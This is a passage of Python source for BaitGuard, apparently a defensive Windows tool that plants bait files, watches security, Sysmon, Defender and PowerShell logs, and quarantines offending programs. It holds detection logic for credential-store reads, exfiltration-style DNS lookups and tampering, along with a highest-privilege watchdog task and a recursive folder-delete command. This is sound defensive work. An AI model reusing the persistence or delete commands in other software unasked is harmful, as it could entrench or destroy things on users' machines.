    ("Zwischenablage", "Clipboard"), ("Defender-Schnellscan", "Defender quick scan"), ("Defender-Vollscan", "Defender full scan"),
    ("in Quarantaene", "quarantined"), ("Quarantaene", "quarantine"),
    ("PowerShell-Skript", "PowerShell script"), ("Ueberwachung", "Monitoring"),
]


# Common event texts in more languages (same order as EVENT_KEYS).
# Everything missing here appears in English.
EVENT_KEYS = (
    "nachgemeldet (BaitGuard lief nicht)", "nur gewarnt (verifizierte App)", "nur gewarnt (Systemprozess)",
    "nur gewarnt (Einstellung)", "Explorer neu gestartet (Fremdcode entfernt)", "Einfrieren fehlgeschlagen",
    "EINGEFROREN", "Internet gesperrt", "BEENDET", "Manipulation", "verschoben/umbenannt/geloescht",
    "Rechte/Besitzer geaendert", "veraendert/ueberschrieben", "BLOCKIERT, nichts gestohlen", "gelesen",
    "versucht BaitGuard zu beenden/anzuhalten/zu manipulieren", "veraendert/loescht viele Dateien in kurzer Zeit",
    "neu eingetragen (startet bei jedem PC-Start)", "fertig - nichts gefunden", "laeuft (dauert einige Minuten) ...",
    "harmlose Zugriffe geprueft", "Treffer in 7 Tagen", "alles ruhig", "Details im Protokoll", "Wochenbericht",
    "Zwischenablage", "Defender-Schnellscan", "Defender-Vollscan", "in Quarantaene", "Quarantaene")
EVENT_TEXT = {lang: dict(zip(EVENT_KEYS, texts, strict=True)) for lang, texts in {
    "es": ("notificado tarde (BaitGuard no estaba activo)", "solo aviso (app verificada)", "solo aviso (proceso del sistema)",
           "solo aviso (ajuste)", "Explorer reiniciado (código ajeno eliminado)", "error al congelar",
           "CONGELADO", "Internet bloqueado", "FINALIZADO", "Manipulación", "movido/renombrado/eliminado",
           "permisos/propietario cambiados", "modificado/sobrescrito", "BLOQUEADO, nada robado", "leído",
           "intenta cerrar/pausar/manipular BaitGuard", "cambia/borra muchos archivos en poco tiempo",
           "añadido (se inicia con cada arranque)", "terminado - nada encontrado", "en curso (tarda unos minutos) ...",
           "accesos inofensivos revisados", "detecciones en 7 días", "todo tranquilo", "detalles en el registro", "Resumen semanal",
           "Portapapeles", "Análisis rápido de Defender", "Análisis completo de Defender", "en cuarentena", "cuarentena"),
    "fr": ("signalé en retard (BaitGuard ne tournait pas)", "simple avertissement (app vérifiée)",
           "simple avertissement (processus système)", "simple avertissement (réglage)",
           "Explorer redémarré (code étranger supprimé)", "échec du gel",
           "GELÉ", "Internet bloqué", "ARRÊTÉ", "Manipulation", "déplacé/renommé/supprimé",
           "droits/propriétaire modifiés", "modifié/écrasé", "BLOQUÉ, rien volé", "lu",
           "tente d'arrêter/suspendre/manipuler BaitGuard", "modifie/supprime beaucoup de fichiers en peu de temps",
           "nouvelle entrée (démarre à chaque démarrage du PC)", "terminé - rien trouvé", "en cours (quelques minutes) ...",
           "accès inoffensifs vérifiés", "alertes en 7 jours", "tout est calme", "détails dans le journal", "Résumé hebdomadaire",
           "Presse-papiers", "Analyse rapide Defender", "Analyse complète Defender", "en quarantaine", "quarantaine"),
    "it": ("segnalato in ritardo (BaitGuard non era attivo)", "solo avviso (app verificata)", "solo avviso (processo di sistema)",
           "solo avviso (impostazione)", "Explorer riavviato (codice estraneo rimosso)", "congelamento non riuscito",
           "CONGELATO", "Internet bloccato", "TERMINATO", "Manomissione", "spostato/rinominato/eliminato",
           "permessi/proprietario cambiati", "modificato/sovrascritto", "BLOCCATO, niente rubato", "letto",
           "tenta di chiudere/sospendere/manomettere BaitGuard", "modifica/elimina molti file in poco tempo",
           "nuova voce (parte a ogni avvio del PC)", "finito - niente trovato", "in corso (richiede qualche minuto) ...",
           "accessi innocui controllati", "rilevamenti in 7 giorni", "tutto tranquillo", "dettagli nel registro",
           "Riepilogo settimanale", "Appunti", "Scansione rapida Defender", "Scansione completa Defender",
           "in quarantena", "quarantena"),
    "nl": ("later gemeld (BaitGuard draaide niet)", "alleen gewaarschuwd (geverifieerde app)",
           "alleen gewaarschuwd (systeemproces)", "alleen gewaarschuwd (instelling)",
           "Verkenner opnieuw gestart (vreemde code verwijderd)", "bevriezen mislukt",
           "BEVROREN", "internet geblokkeerd", "BEËINDIGD", "Manipulatie", "verplaatst/hernoemd/verwijderd",
           "rechten/eigenaar gewijzigd", "gewijzigd/overschreven", "GEBLOKKEERD, niets gestolen", "gelezen",
           "probeert BaitGuard te beëindigen/pauzeren/manipuleren", "wijzigt/verwijdert veel bestanden in korte tijd",
           "nieuw toegevoegd (start bij elke pc-start)", "klaar - niets gevonden", "bezig (duurt een paar minuten) ...",
           "onschuldige toegangen gecontroleerd", "detecties in 7 dagen", "alles rustig", "details in het logboek",
           "Weekoverzicht", "Klembord", "Defender snelle scan", "Defender volledige scan", "in quarantaine", "quarantaine"),
    "pt": ("notificado depois (BaitGuard não estava rodando)", "apenas aviso (app verificado)", "apenas aviso (processo do sistema)",
           "apenas aviso (configuração)", "Explorer reiniciado (código estranho removido)", "falha ao congelar",
           "CONGELADO", "Internet bloqueada", "ENCERRADO", "Adulteração", "movido/renomeado/excluído",
           "permissões/proprietário alterados", "alterado/sobrescrito", "BLOQUEADO, nada roubado", "lido",
           "tenta encerrar/pausar/adulterar o BaitGuard", "altera/exclui muitos arquivos em pouco tempo",
           "nova entrada (inicia com o PC)", "concluído - nada encontrado", "em andamento (leva alguns minutos) ...",
           "acessos inofensivos verificados", "detecções em 7 dias", "tudo tranquilo", "detalhes no log", "Resumo semanal",
           "Área de transferência", "Verificação rápida do Defender", "Verificação completa do Defender",
           "em quarentena", "quarentena"),
    "pl": ("zgłoszone później (BaitGuard nie działał)", "tylko ostrzeżenie (zweryfikowana aplikacja)",
           "tylko ostrzeżenie (proces systemowy)", "tylko ostrzeżenie (ustawienie)",
           "Eksplorator uruchomiony ponownie (obcy kod usunięty)", "zamrożenie nie powiodło się",
           "ZAMROŻONO", "Internet zablokowany", "ZAKOŃCZONO", "Manipulacja", "przeniesiono/zmieniono nazwę/usunięto",
           "zmieniono uprawnienia/właściciela", "zmieniono/nadpisano", "ZABLOKOWANO, nic nie skradziono", "odczytano",
           "próbuje zamknąć/wstrzymać/zmanipulować BaitGuard", "zmienia/usuwa wiele plików w krótkim czasie",
           "nowy wpis (uruchamia się przy każdym starcie PC)", "gotowe - nic nie znaleziono", "trwa (potrwa kilka minut) ...",
           "sprawdzone nieszkodliwe dostępy", "wykryć w ciągu 7 dni", "wszystko spokojnie", "szczegóły w dzienniku",
           "Raport tygodniowy", "Schowek", "Szybkie skanowanie Defender", "Pełne skanowanie Defender",
           "w kwarantannie", "kwarantanna"),
    "tr": ("geç bildirildi (BaitGuard çalışmıyordu)", "yalnızca uyarı (doğrulanmış uygulama)", "yalnızca uyarı (sistem işlemi)",
           "yalnızca uyarı (ayar)", "Explorer yeniden başlatıldı (yabancı kod kaldırıldı)", "dondurma başarısız",
           "DONDURULDU", "İnternet engellendi", "SONLANDIRILDI", "Kurcalama", "taşındı/yeniden adlandırıldı/silindi",
           "izinler/sahip değiştirildi", "değiştirildi/üzerine yazıldı", "ENGELLENDİ, hiçbir şey çalınmadı", "okundu",
           "BaitGuard'ı kapatmaya/durdurmaya/kurcalamaya çalışıyor", "kısa sürede çok sayıda dosyayı değiştiriyor/siliyor",
           "yeni eklendi (her açılışta başlar)", "bitti - hiçbir şey bulunamadı", "çalışıyor (birkaç dakika sürer) ...",
           "zararsız erişim kontrol edildi", "tespit (7 gün)", "her şey sakin", "ayrıntılar günlükte", "Haftalık özet",
           "Pano", "Defender hızlı tarama", "Defender tam tarama", "karantinada", "karantina"),
    "ru": ("сообщено позже (BaitGuard не работал)", "только предупреждение (проверенное приложение)",
           "только предупреждение (системный процесс)", "только предупреждение (настройка)",
           "Проводник перезапущен (чужой код удалён)", "не удалось заморозить",
           "ЗАМОРОЖЕНО", "интернет заблокирован", "ЗАВЕРШЕНО", "Вмешательство", "перемещено/переименовано/удалено",
           "изменены права/владелец", "изменено/перезаписано", "ЗАБЛОКИРОВАНО, ничего не украдено", "прочитано",
           "пытается завершить/приостановить/изменить BaitGuard", "изменяет/удаляет много файлов за короткое время",
           "добавлено (запускается при каждом старте ПК)", "готово - ничего не найдено", "выполняется (займёт несколько минут) ...",
           "безопасных обращений проверено", "срабатываний за 7 дней", "всё спокойно", "подробности в журнале",
           "Недельный отчёт", "Буфер обмена", "Быстрая проверка Defender", "Полная проверка Defender",
           "в карантине", "карантин"),
}.items()}


ACCESS_I18N = {}  # access sentences per language (same order as the first 8 entries of EN)
for _lang, _texts in {
    "es": ("intentó leer el archivo – Windows lo bloqueó, no se robó nada",
           "intentó modificar el archivo – Windows lo bloqueó, el archivo no ha cambiado",
           "intentó renombrar, mover o eliminar el archivo – Windows lo bloqueó, el archivo no ha cambiado",
           "intentó cambiar los permisos del archivo – Windows lo bloqueó",
           "renombró, movió o eliminó el archivo", "cambió los permisos del archivo", "leyó el archivo", "modificó el archivo"),
    "fr": ("a tenté de lire le fichier – Windows l'a bloqué, rien n'a été volé",
           "a tenté de modifier le fichier – Windows l'a bloqué, le fichier est intact",
           "a tenté de renommer, déplacer ou supprimer le fichier – Windows l'a bloqué, le fichier est intact",
           "a tenté de modifier les droits du fichier – Windows l'a bloqué",
           "a renommé, déplacé ou supprimé le fichier", "a modifié les droits du fichier", "a lu le fichier",
           "a modifié le fichier"),
    "it": ("ha tentato di leggere il file – Windows l'ha bloccato, niente è stato rubato",
           "ha tentato di modificare il file – Windows l'ha bloccato, il file è invariato",
           "ha tentato di rinominare, spostare o eliminare il file – Windows l'ha bloccato, il file è invariato",
           "ha tentato di cambiare i permessi del file – Windows l'ha bloccato",
           "ha rinominato, spostato o eliminato il file", "ha cambiato i permessi del file", "ha letto il file",
           "ha modificato il file"),
    "nl": ("probeerde het bestand te lezen – Windows heeft het geblokkeerd, er is niets gestolen",
           "probeerde het bestand te wijzigen – Windows heeft het geblokkeerd, het bestand is ongewijzigd",
           "probeerde het bestand te hernoemen, verplaatsen of verwijderen – Windows heeft het geblokkeerd, het bestand is ongewijzigd",
           "probeerde de rechten van het bestand te wijzigen – Windows heeft het geblokkeerd",
           "heeft het bestand hernoemd, verplaatst of verwijderd", "heeft de rechten van het bestand gewijzigd",
           "heeft het bestand gelezen", "heeft het bestand gewijzigd"),
    "pt": ("tentou ler o arquivo – o Windows bloqueou, nada foi roubado",
           "tentou alterar o arquivo – o Windows bloqueou, o arquivo não foi alterado",
           "tentou renomear, mover ou excluir o arquivo – o Windows bloqueou, o arquivo não foi alterado",
           "tentou alterar as permissões do arquivo – o Windows bloqueou",
           "renomeou, moveu ou excluiu o arquivo", "alterou as permissões do arquivo", "leu o arquivo", "alterou o arquivo"),
    "pl": ("próbował odczytać plik – Windows to zablokował, nic nie skradziono",
           "próbował zmienić plik – Windows to zablokował, plik jest bez zmian",
           "próbował zmienić nazwę, przenieść lub usunąć plik – Windows to zablokował, plik jest bez zmian",
           "próbował zmienić uprawnienia pliku – Windows to zablokował",
           "zmienił nazwę, przeniósł lub usunął plik", "zmienił uprawnienia pliku", "odczytał plik", "zmienił plik"),
    "tr": ("dosyayı okumaya çalıştı – Windows engelledi, hiçbir şey çalınmadı",
           "dosyayı değiştirmeye çalıştı – Windows engelledi, dosya değişmedi",
           "dosyayı yeniden adlandırmaya, taşımaya veya silmeye çalıştı – Windows engelledi, dosya değişmedi",
           "dosyanın izinlerini değiştirmeye çalıştı – Windows engelledi",
           "dosyayı yeniden adlandırdı, taşıdı veya sildi", "dosyanın izinlerini değiştirdi", "dosyayı okudu",
           "dosyayı değiştirdi"),
    "ru": ("пытался прочитать файл – Windows заблокировал, ничего не украдено",
           "пытался изменить файл – Windows заблокировал, файл не изменён",
           "пытался переименовать, переместить или удалить файл – Windows заблокировал, файл не изменён",
           "пытался изменить права доступа к файлу – Windows заблокировал",
           "переименовал, переместил или удалил файл", "изменил права доступа к файлу", "прочитал файл", "изменил файл"),
}.items():
    ACCESS_I18N[_lang] = dict(zip([de for de, _ in EN[:8]], _texts, strict=True))


def translate(text, lang):
    """Output a German event text in lang; whatever is missing in that language comes in English."""
    if lang == "de":
        return text
    own = {**EVENT_TEXT.get(lang, {}), **ACCESS_I18N.get(lang, {})}
    for de, en in EN:  # order of EN stays: long sentences before their fragments
        text = text.replace(de, own.get(de, en))
    return text


def to_en(text):
    """Translate known German event texts; unknown ones stay German."""
    return translate(text, "en")


def file_sha256(path):
    st = os.stat(path)
    key = (os.path.normcase(path), st.st_size, st.st_mtime_ns)
    if key not in _HASHES:
        h = hashlib.sha256()
        with open(path, "rb") as f:
            for chunk in iter(lambda: f.read(1 << 20), b""):
                h.update(chunk)
        if len(_HASHES) > 500:
            _HASHES.clear()
        _HASHES[key] = h.hexdigest()
    return _HASHES[key]


def is_allowed(path, allowed=None):
    """Always allowed by the user? Applies only to exactly this file: replaced/updated -> warning again."""
    allowed = load_json(ALLOWED, []) if allowed is None else allowed
    if not path or not isinstance(allowed, list):
        return False
    norm = os.path.normcase(path)
    hashes = {a.get("sha256") for a in allowed if isinstance(a, dict) and os.path.normcase(str(a.get("path", ""))) == norm}
    if not hashes:
        return False
    try:
        return file_sha256(path) in hashes
    except OSError:
        return False


def allow_program(path):
    allowed = [a for a in load_json(ALLOWED, []) if isinstance(a, dict)
               and os.path.normcase(str(a.get("path", ""))) != os.path.normcase(path)]
    allowed.append({"path": path, "sha256": file_sha256(path)})
    save_json(ALLOWED, allowed)


def unallow_program(path):
    save_json(ALLOWED, [a for a in load_json(ALLOWED, []) if isinstance(a, dict) and a.get("path") != path])


def quarantine_ok(path):
    """Only programs from user folders: never Windows, Program Files or script programs (your Python!)."""
    p = (path or "").lower()
    return (bool(p) and os.path.isfile(path) and not in_system_dir(p) and not p.startswith(ADMIN_PREFIXES)
            and os.path.basename(p) not in SCRIPT_HOSTS and p != OWN_EXE)


@contextlib.contextmanager
def pinned(path, is_dir=False):
    """Opens file/folder and keeps the handle open: meanwhile nobody can rename a parent folder or
    swap it for a junction (Windows refuses). Returns the real location (junctions resolved) for checking.
    Without this, malware could redirect the folder between check and move and make BaitGuard (admin) e.g.
    move its own BaitGuard.exe in Program Files "into quarantine"."""
    k32 = ctypes.WinDLL("kernel32", use_last_error=True)
    k32.CreateFileW.restype = ctypes.c_void_p
    k32.CreateFileW.argtypes = [ctypes.c_wchar_p, ctypes.c_ulong, ctypes.c_ulong, ctypes.c_void_p,
                                ctypes.c_ulong, ctypes.c_ulong, ctypes.c_void_p]
    k32.GetFinalPathNameByHandleW.argtypes = [ctypes.c_void_p, ctypes.c_wchar_p, ctypes.c_ulong, ctypes.c_ulong]
    k32.CloseHandle.argtypes = [ctypes.c_void_p]
    # read attributes + SYNCHRONIZE; all share modes (also delete: our own move); do not follow reparse point
    h = k32.CreateFileW(path, 0x80 | 0x00100000, 7, None, 3, 0x00200000 | (0x02000000 if is_dir else 0), None)
    if h is None or h == ctypes.c_void_p(-1).value:
        raise ctypes.WinError(ctypes.get_last_error())
    try:
        buf = ctypes.create_unicode_buffer(32768)
        n = k32.GetFinalPathNameByHandleW(h, buf, 32768, 0)
        real = buf.value[:n] if 0 < n < 32768 else ""
        if real.startswith("\\\\?\\UNC\\"):
            real = "\\\\" + real[8:]
        elif real.startswith("\\\\?\\"):
            real = real[4:]
        yield real
    finally:
        k32.CloseHandle(h)


def same_path(a, b):
    return bool(a) and os.path.normcase(os.path.abspath(a)) == os.path.normcase(os.path.abspath(b))


def quarantine_file(path):
    """Move a killed program into the locked folder. Returns: new path or None."""
    if not SETTINGS["quarantine"] or not quarantine_ok(path):
        return None
    os.makedirs(QUARANTINE_DIR, exist_ok=True)
    for _ in range(10):  # the killed process releases the file only after a moment
        try:
            with pinned(path) as real:
                if not same_path(real, path) or is_reparse(real) or not quarantine_ok(real):
                    log(f"Quarantaene abgelehnt: {path} liegt in Wirklichkeit unter {real} (Junction?)")
                    return None
                digest = file_sha256(real)
                dest = os.path.join(QUARANTINE_DIR, digest + ".quarantine")
                shutil.move(real, dest)
            break
        except OSError:
            time.sleep(0.5)
    else:
        return None
    items = [q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") != digest]
    items.append({"id": digest, "path": path, "time": datetime.datetime.now().isoformat(timespec="seconds")})
    save_json(QUARANTINE, items)
    log(f"In Quarantaene: {path}")
    return dest


def _quarantine_item(qid):
    if not isinstance(qid, str) or not re.fullmatch(r"[0-9a-f]{64}", qid):
        return None
    return next((q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") == qid), None)


def restore_file(qid):
    item = _quarantine_item(qid)
    if not item:
        return "nicht gefunden"
    dst = item["path"]
    d = os.path.dirname(dst)
    while d and os.path.dirname(d) != d:  # a junction could redirect the write-back to C:\Windows
        if is_reparse(d):
            return "Zielordner ist eine Verknuepfung - nicht wiederhergestellt"
        d = os.path.dirname(d)
    if os.path.exists(dst):
        return "Am Originalort liegt schon eine Datei"
    os.makedirs(os.path.dirname(dst), exist_ok=True)
    with pinned(os.path.dirname(dst), True) as real:  # pin the target folder: no redirect between check and write
        if not same_path(real, os.path.dirname(dst)):
            return "Zielordner ist eine Verknuepfung - nicht wiederhergestellt"
        if os.path.exists(dst):
            return "Am Originalort liegt schon eine Datei"
        shutil.move(os.path.join(QUARANTINE_DIR, qid + ".quarantine"), dst)
    save_json(QUARANTINE, [q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") != qid])
    log(f"Aus Quarantaene wiederhergestellt: {dst}")
    return ""


def delete_quarantined(qid):
    if not _quarantine_item(qid):
        return "nicht gefunden"
    f = os.path.join(QUARANTINE_DIR, qid + ".quarantine")
    if os.path.exists(f):
        os.remove(f)
    save_json(QUARANTINE, [q for q in load_json(QUARANTINE, []) if isinstance(q, dict) and q.get("id") != qid])
    log(f"Aus Quarantaene geloescht: {qid}")
    return ""


def latest_release():
    """(tag, ZIP URL, SHA256 URL) of the newest GitHub release."""
    import urllib.request
    req = urllib.request.Request(f"https://api.github.com/repos/{GITHUB_REPO}/releases/latest",
                                 headers={"User-Agent": "BaitGuard", "Accept": "application/vnd.github+json"})
    with urllib.request.urlopen(req, timeout=15) as r:
        data = json.load(r)
    prefix = f"https://github.com/{GITHUB_REPO}/releases/download/"
    urls = {a.get("name", ""): a.get("browser_download_url", "") for a in data.get("assets", [])}
    zip_name = next((n for n in urls if n.endswith("-windows.zip") and urls[n].startswith(prefix)), None)
    sha = urls.get(f"{zip_name}.sha256", "") if zip_name else ""
    return data.get("tag_name", ""), urls.get(zip_name), sha if sha.startswith(prefix) else None


def install_update(zip_url, sha_url):
    """Download ZIP, compare checksum, extract, helper script replaces Program Files and restarts."""
    import urllib.request, zipfile
    work = os.path.join(APP_DIR, "update")
    shutil.rmtree(work, ignore_errors=True)
    os.makedirs(work)
    z = os.path.join(work, "new.zip")
    urllib.request.urlretrieve(zip_url, z)
    with urllib.request.urlopen(sha_url, timeout=15) as r:
        want = r.read().decode().split()[0].lower()
    if file_sha256(z) != want:
        raise ValueError("Checksum mismatch - update cancelled")
    with zipfile.ZipFile(z) as f:
        for name in f.namelist():  # no paths outside the update folder (../)
            if name.startswith(("/", "\\")) or ".." in name.replace("\\", "/").split("/"):
                raise ValueError(f"unsicherer Pfad im ZIP: {name}")
        f.extractall(work)
    new = os.path.join(work, "BaitGuard")
    if not os.path.isfile(os.path.join(new, "BaitGuard.exe")):
        raise ValueError("BaitGuard.exe missing in the update")
    # The new version replaces itself (own window, no CMD). It runs from the admin-protected
    # update folder and inherits admin rights; run_updater() checks the folder once more.
    exe = os.path.join(new, "BaitGuard.exe")
    flags = subprocess.CREATE_NEW_PROCESS_GROUP
    try:
        subprocess.Popen([exe, "--updater"], cwd=new, creationflags=flags | 0x01000000)  # BREAKAWAY_FROM_JOB
    except OSError:
        subprocess.Popen([exe, "--updater"], cwd=new, creationflags=flags)


def load_settings(data=None):
    """settings.json -> SETTINGS. Unknown keys or wrong values: keep the default."""
    data = load_json(SETTINGS_FILE, {}) if data is None else data
    SETTINGS.clear()
    SETTINGS.update(DEFAULT_SETTINGS)
    if isinstance(data, dict):
        SETTINGS.update({k: v for k, v in data.items()
                         if k in DEFAULT_SETTINGS and type(v) is type(DEFAULT_SETTINGS[k])})
    if SETTINGS["reaction"] not in REACTIONS:
        SETTINGS["reaction"] = "freeze"
    if SETTINGS["full_scan_days"] not in SCAN_DAYS:
        SETTINGS["full_scan_days"] = 30
    if SETTINGS["language"] not in LANGS:
        SETTINGS["language"] = "auto"


def uninstall_baits():
    STOPPING.set()
    with GUARD_LOCK:  # let a running self-check finish first (it would place baits again)
        try:
            set_autostart(False)
        except Exception as e:
            log(f"Autostart entfernen fehlgeschlagen: {e}")
        enable_security_privilege()
        for s in load_state():
            try:
                remove_bait(s["path"], s.get("root"))
            except OSError as e:
                log(f"Konnte {s['path']} nicht entfernen: {e}")
        for path in load_json(STORES, []):
            try:
                unaudit_store(path)
            except Exception as e:
                log(f"Ueberwachung von {path} nicht entfernt: {e!r}")
        unblock_internet()  # do not leave firewall blocks orphaned
        try:
            set_audit(False)
        except Exception as e:
            log(f"auditpol zuruecksetzen fehlgeschlagen: {e}")
        shutil.rmtree(APP_DIR, ignore_errors=True)
    if getattr(sys, "frozen", False):  # a running .exe cannot delete itself: shortly afterwards
        subprocess.Popen(f'"{sysexe("cmd.exe")}" /d /c ping -n 4 127.0.0.1 >nul & rmdir /s /q "{PROGRAM_DIR}"',
                         creationflags=subprocess.CREATE_NO_WINDOW)


def set_autostart(enable):
    """Scheduled task: start with admin rights at every logon, without UAC prompt.
    Second trigger every minute = watchdog: if BaitGuard is killed, it runs again shortly after."""
    if enable:
        if getattr(sys, "frozen", False):
            action = f"New-ScheduledTaskAction -Execute '{os.path.join(PROGRAM_DIR, 'BaitGuard.exe')}'"
        else:  # development mode: script directly (less secure, files live in the user folder)
            pythonw = os.path.join(os.path.dirname(sys.executable), "pythonw.exe")
            action = (f"New-ScheduledTaskAction -Execute '{pythonw}' "
                      f"-Argument '\"{os.path.abspath(__file__)}\"'")
        import win32api
        user = win32api.GetUserNameEx(2).replace("'", "''")  # from the logon token, not from %USERNAME% (HKCU)
        ps = (f"$a={action};"
              f"$u='{user}';"
              "$t1=New-ScheduledTaskTrigger -AtLogOn -User $u;"
              "$t2=New-ScheduledTaskTrigger -Once -At (Get-Date) -RepetitionInterval (New-TimeSpan -Minutes 1);"
              "$p=New-ScheduledTaskPrincipal -UserId $u -RunLevel Highest -LogonType Interactive;"
              # without these settings Windows ends the task after 72 h or on battery
              "$s=New-ScheduledTaskSettingsSet -ExecutionTimeLimit 0 -AllowStartIfOnBatteries "
              "-DontStopIfGoingOnBatteries -MultipleInstances IgnoreNew -RestartCount 999 "
              "-RestartInterval (New-TimeSpan -Minutes 1);"
              "Register-ScheduledTask -TaskName BaitGuard -Action $a -Trigger @($t1,$t2) -Principal $p "
              "-Settings $s -Force | Out-Null")
    else:
        ps = "Unregister-ScheduledTask -TaskName BaitGuard -Confirm:$false -ErrorAction SilentlyContinue"
    # Time limit: if WMI hangs (task scheduler runs through it), startup must not block forever
    powershell(ps, ("Microsoft.PowerShell.Utility", "ScheduledTasks"), check=True, capture_output=True,
               creationflags=subprocess.CREATE_NO_WINDOW, timeout=60)


def utc_stamp(dt):
    return dt.strftime("%Y-%m-%dT%H:%M:%S.000Z")


SEEN_LOCK = threading.Lock()
SEEN_MAX = [None]


def mark_seen(dt):
    """Everything up to here is reported: replay none of it at the next start."""
    with SEEN_LOCK:
        if SEEN_MAX[0] is not None and dt <= SEEN_MAX[0]:
            return
        SEEN_MAX[0] = dt
        with open(LAST_SEEN, "w") as f:
            f.write(dt.strftime("%Y-%m-%dT%H:%M:%S.%fZ"))


class Watcher:
    """Subscribes to security events live and freezes anyone who touches a bait."""
    # 4656 = access requested (also DENIED), 4663 = access done, 4719 = audit changed, 1102 = log cleared
    IDS = "EventID=4656 or EventID=4663 or EventID=4719 or EventID=1102"
    QUERY = f"*[System[({IDS})]]"
    # Sysmon (optional): 1 = process start (ClickFix), 9 = raw disk read, 10 = access to the
    # BaitGuard process, 20 = WMI autostart, 22 = DNS query (Telegram/Discord/upload sites),
    # 11/26 = file created/deleted in Documents & co. (ransomware behavior)
    SYSMON_IDS = "EventID=1 or EventID=9 or EventID=10 or EventID=11 or EventID=20 or EventID=22 or EventID=26"
    SYSMON_QUERY = f"*[System[({SYSMON_IDS})]]"
    # Defender: 1116 malware found, 5001 real-time protection off, 5007 setting/exclusion changed,
    # 5010/5012 scan off, 5013 tamper protection blocked a disable attempt, 1015 suspicious
    # behavior, 1117 removed, 1118/1119 removal failed, 1121 attack surface rule blocked
    DEFENDER_IDS = ("EventID=1116 or EventID=5001 or EventID=5007 or EventID=5010 or EventID=5012 or EventID=5013"
                    " or EventID=1015 or EventID=1117 or EventID=1118 or EventID=1119 or EventID=1121")

    def __init__(self, out_queue):
        self.q = out_queue
        self.own_pid = os.getpid()
        self.seen = {}
        self.replay_after = None  # replay: everything up to here was already reported live
        self.planned_stop = False  # last stop was planned (setup/update/user): do not replay its process access
        self.paths, self.ids = set(), set()
        self.sub = self.sysmon_sub = self.defender_sub = self.ps_sub = None
        self.sysmon_alive = True
        self.broken = False
        self.raw_logged = set()  # programs whose raw disk access is already logged
        self.counts, self.counts_t = {}, time.time()  # events per type: shows in the log what costs CPU
        self.stores = []  # [(path_lower, name)] real password stores with read auditing
        self.once = {}  # key -> time: report only once (per PID, path, domain ...)
        self.ps_parts = {}  # ScriptBlockId -> {part number: text}: long scripts come in parts
        self.ransom = {}  # pid -> times of suspicious file changes

    def update(self, state):
        paths = {s["path"].lower() for s in state} | {s["root"].lower() for s in state if s.get("root")}
        ids = {tuple(i) for s in state for i in s.get("ids", [])}
        self.paths, self.ids = paths, ids  # assign new objects: the callback thread reads in parallel

    def is_bait(self, object_name):
        if not object_name:
            return False
        if object_name.lower() in self.paths:
            return True
        return file_ident(object_name) in self.ids  # moved, hardlink, shadow copy

    def start(self):
        import win32evtlog
        self.sub = win32evtlog.EvtSubscribe("Security", win32evtlog.EvtSubscribeToFutureEvents,
                                            Query=self.QUERY, Callback=self._on_event)
        try:
            self.sysmon_sub = win32evtlog.EvtSubscribe(SYSMON_CHANNEL, win32evtlog.EvtSubscribeToFutureEvents,
                                                       Query=self.SYSMON_QUERY, Callback=self._on_event)
        except Exception:
            self.sysmon_sub = None  # Sysmon not installed
        try:
            self.defender_sub = win32evtlog.EvtSubscribe(DEFENDER_CHANNEL, win32evtlog.EvtSubscribeToFutureEvents,
                                                         Query=f"*[System[({self.DEFENDER_IDS})]]",
                                                         Callback=self._on_event)
        except Exception:
            self.defender_sub = None  # other antivirus instead of Defender
        try:
            self.ps_sub = win32evtlog.EvtSubscribe(PS_CHANNEL, win32evtlog.EvtSubscribeToFutureEvents,
                                                   Query="*[System[(EventID=4104)]]", Callback=self._on_event)
        except Exception:
            self.ps_sub = None

    def replay_since(self, since):
        """Replay accesses that happened while BaitGuard was not running."""
        import win32evtlog
        self.replay_after = since
        when = f"TimeCreated[@SystemTime>='{utc_stamp(since)}']"
        for channel, ids in (("Security", self.IDS), (SYSMON_CHANNEL, self.SYSMON_IDS),
                             (DEFENDER_CHANNEL, self.DEFENDER_IDS), (PS_CHANNEL, "EventID=4104")):
            try:
                h = win32evtlog.EvtQuery(channel, win32evtlog.EvtQueryChannelPath, f"*[System[({ids}) and {when}]]")
            except Exception:
                continue
            while True:
                batch = win32evtlog.EvtNext(h, 50)
                if not batch:
                    break
                for evt in batch:
                    try:
                        self._process(win32evtlog.EvtRender(evt, win32evtlog.EvtRenderEventXml), live=False)
                    except Exception as e:  # a broken event must not abort the replay
                        log(f"Fehler beim Nachmelden: {e!r}")

    def _on_event(self, action, _ctx, evt):
        import win32evtlog
        if action == win32evtlog.EvtSubscribeActionError:
            self.broken = True  # guard_loop subscribes again
            return
        if action != win32evtlog.EvtSubscribeActionDeliver:
            return
        try:
            self._process(win32evtlog.EvtRender(evt, win32evtlog.EvtRenderEventXml), live=True)
        except Exception as e:  # callback must never die, otherwise monitoring ends
            log(f"Fehler im Ereignis-Handler: {e!r}")

    def _process(self, xml_text, live):
        ev = parse_event(xml_text)
        k = f'{ev["provider"].split("-")[-1]} {ev["id"]}'
        self.counts[k] = self.counts.get(k, 0) + 1
        if time.time() - self.counts_t > 600:
            top = sorted(self.counts.items(), key=lambda x: -x[1])[:6]
            log("Ereignisse (10 min): " + ", ".join(f"{n} x {k}" for k, n in top))
            self.counts, self.counts_t = {}, time.time()
        if not live and self.replay_after and ev["time"] and ev["time"] <= self.replay_after:
            return  # already reported live (query rounds down to whole seconds)
        if ev["provider"] == DEFENDER_PROVIDER:
            problem = defender_problem(ev)
            # 1121 often reports the same blocked file every second
            if problem and (ev["id"] != 1121 or self._once(("1121", ev["data"].get("Path", "").lower()), 3600)):
                self.report("Windows Defender", problem, alarm=ev["id"] not in (1117, 1121))
            return
        if ev["provider"] == "Microsoft-Windows-PowerShell":
            if ev["id"] == 4104 and SETTINGS["guard_powershell"]:
                self._ps_block(ev, xml_text, live)
            return
        if ev["id"] == 4719 and FILE_SYSTEM_AUDIT.lower() in xml_text.lower():
            if own_audit_change(ev["time"]):
                return  # BaitGuard turned on auditing itself
            self.report("Windows-Dateiueberwachung", "wurde geaendert (evtl. abgeschaltet)")
            return
        if ev["id"] == 1102:
            self.report("Windows-Sicherheitsprotokoll", "wurde geloescht - jemand verwischt Spuren")
            return
        if ev["provider"] == "Microsoft-Windows-Sysmon":
            self._sysmon(ev, live)
            return
        if ev["id"] in (4656, 4663):
            store = store_hit(ev["object"], self.stores)
            if store:  # before is_bait: browsers read constantly, file_ident per event would be expensive
                if ev["id"] == 4663 and SETTINGS["guard_stores"]:
                    self._store_read(ev, store, live)
                return
        if ev["id"] not in (4656, 4663) or not self.is_bait(ev["object"]):
